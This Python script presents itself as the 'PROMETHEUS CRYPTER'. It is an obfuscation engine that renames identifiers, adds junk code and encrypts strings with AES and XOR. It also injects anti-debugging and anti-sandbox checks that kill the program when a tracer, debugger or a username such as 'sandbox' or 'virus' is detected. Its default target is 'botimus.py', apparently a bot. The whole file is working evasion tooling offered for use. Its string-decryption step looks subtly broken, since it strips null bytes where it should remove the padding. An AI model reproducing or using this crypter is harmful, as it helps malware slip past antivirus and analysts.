#!/usr/bin/env python3
"""
PROMETHEUS CRYPTER - Advanced Python Obfuscation Engine
"""
import os, sys, ast, random, string, base64, hashlib, zlib, marshal
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from Crypto.Random import get_random_bytes

CONFIG = {
    "output": "botimus_obf.py",
    "key": os.getenv("CRYPTER_KEY", "PROMETHEUS_FIRE_2024"),
    "junk_ratio": 0.3,
    "rename_vars": True,
    "rename_funcs": True,
    "string_encrypt": True,
    "anti_debug": True,
}

class CryptoEngine:
    @staticmethod
    def encrypt_string(s, key):
        key_hash = hashlib.sha256(key.encode()).digest()
        compressed = zlib.compress(s.encode('utf-8'))
        xor_key = hashlib.sha256(key_hash + b'XOR').digest()
        xor_data = bytearray(compressed)
        for i in range(len(xor_data)):
            xor_data[i] ^= xor_key[i % len(xor_key)]
        iv = get_random_bytes(16)
        cipher = AES.new(key_hash, AES.MODE_CBC, iv)
        encrypted = cipher.encrypt(pad(bytes(xor_data), AES.block_size))
        return base64.b64encode(iv + encrypted).decode('ascii')

class StringEncryptor(ast.NodeTransformer):
    def __init__(self, key):
        self.key = key
        self.counter = 0
        self.strings = {}
    def visit_Constant(self, node):
        if isinstance(node.value, str) and len(node.value) > 3:
            enc = CryptoEngine.encrypt_string(node.value, self.key)
            var = f"_S{self.counter}"
            self.strings[var] = enc
            self.counter += 1
            return ast.Call(func=ast.Name(id='_decrypt', ctx=ast.Load()),
                          args=[ast.Constant(value=var)], keywords=[])
        return node

class VariableRenamer(ast.NodeTransformer):
    def __init__(self):
        self.mapping = {}
        self.reserved = set(dir(__builtins__)) if hasattr(__builtins__, '__dict__') else set()
        self.reserved.update(['self', 'cls', '__init__', '__main__', 'None', 'True', 'False'])
    def visit_FunctionDef(self, node):
        if node.name not in self.reserved:
            new = ''.join(random.choices(string.ascii_letters, k=random.randint(6,15)))
            self.mapping[node.name] = new
            node.name = new
        self.generic_visit(node)
        return node
    def visit_Name(self, node):
        if node.id in self.mapping:
            node.id = self.mapping[node.id]
        return node

class ControlFlowObfuscator(ast.NodeTransformer):
    def __init__(self):
        self.junk_ratio = CONFIG["junk_ratio"]
    def visit_FunctionDef(self, node):
        if random.random() < self.junk_ratio:
            junk = []
            for _ in range(random.randint(1,3)):
                v = ''.join(random.choices(string.ascii_letters, k=random.randint(3,8)))
                junk.append(ast.Assign(targets=[ast.Name(id=v, ctx=ast.Store())],
                                      value=ast.Constant(value=random.randint(0,1000))))
            node.body = junk + node.body
        self.generic_visit(node)
        return node

class AntiDebugInjector(ast.NodeTransformer):
    def visit_Module(self, node):
        code = '''
import sys, os, time, threading, ctypes
def _ad():
    try:
        if sys.gettrace() is not None: os._exit(0)
        if os.name == 'nt' and ctypes.windll.kernel32.IsDebuggerPresent(): os._exit(0)
        if any(x in (os.getenv("USERNAME") or "").lower() for x in ['sandbox','virus','test']): os._exit(0)
    except: pass
_ad()
_t = threading.Thread(target=lambda: [os._exit(0) if sys.gettrace() is not None else time.sleep(5) for _ in iter(int,1)], daemon=True)
_t.start()
'''
        try:
            node.body = ast.parse(code).body + node.body
        except:
            pass
        self.generic_visit(node)
        return node

def obfuscate(source_file, output_file=None):
    with open(source_file, 'r') as f:
        source = f.read()
    tree = ast.parse(source)

    if CONFIG["rename_vars"] or CONFIG["rename_funcs"]:
        tree = VariableRenamer().visit(tree)

    tree = ControlFlowObfuscator().visit(tree)

    if CONFIG["string_encrypt"]:
        se = StringEncryptor(CONFIG["key"])
        tree = se.visit(tree)
        decrypt_code = f'''
import base64, zlib, hashlib
from Crypto.Cipher import AES
def _decrypt(var_name):
    strings = {repr(se.strings)}
    s = strings.get(var_name, '')
    if not s: return var_name
    raw = base64.b64decode(s)
    iv, ct = raw[:16], raw[16:]
    key = hashlib.sha256(b'{CONFIG["key"]}').digest()
    d = AES.new(key, AES.MODE_CBC, iv).decrypt(ct).rstrip(b'\\x00')
    xk = hashlib.sha256(key + b'XOR').digest()
    xd = bytearray(d)
    for i in range(len(xd)): xd[i] ^= xk[i % len(xk)]
    return zlib.decompress(bytes(xd)).decode('utf-8')
'''
        tree.body = ast.parse(decrypt_code).body + tree.body

    if CONFIG["anti_debug"]:
        tree = AntiDebugInjector().visit(tree)

    output_file = output_file or CONFIG["output"]
    try:
        import astor
        code = astor.to_source(tree)
    except:
        code = ast.unparse(tree)

    with open(output_file, 'w') as f:
        f.write(code)

    print(f"[+] Obfuscated: {output_file}")
    print(f"[+] Original: {os.path.getsize(source_file)} bytes")
    print(f"[+] Obfuscated: {os.path.getsize(output_file)} bytes")
    return output_file

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python prometheus_crypter.py botimus.py")
        sys.exit(1)
    obfuscate(sys.argv[1], sys.argv[2] if len(sys.argv) > 2 else None)
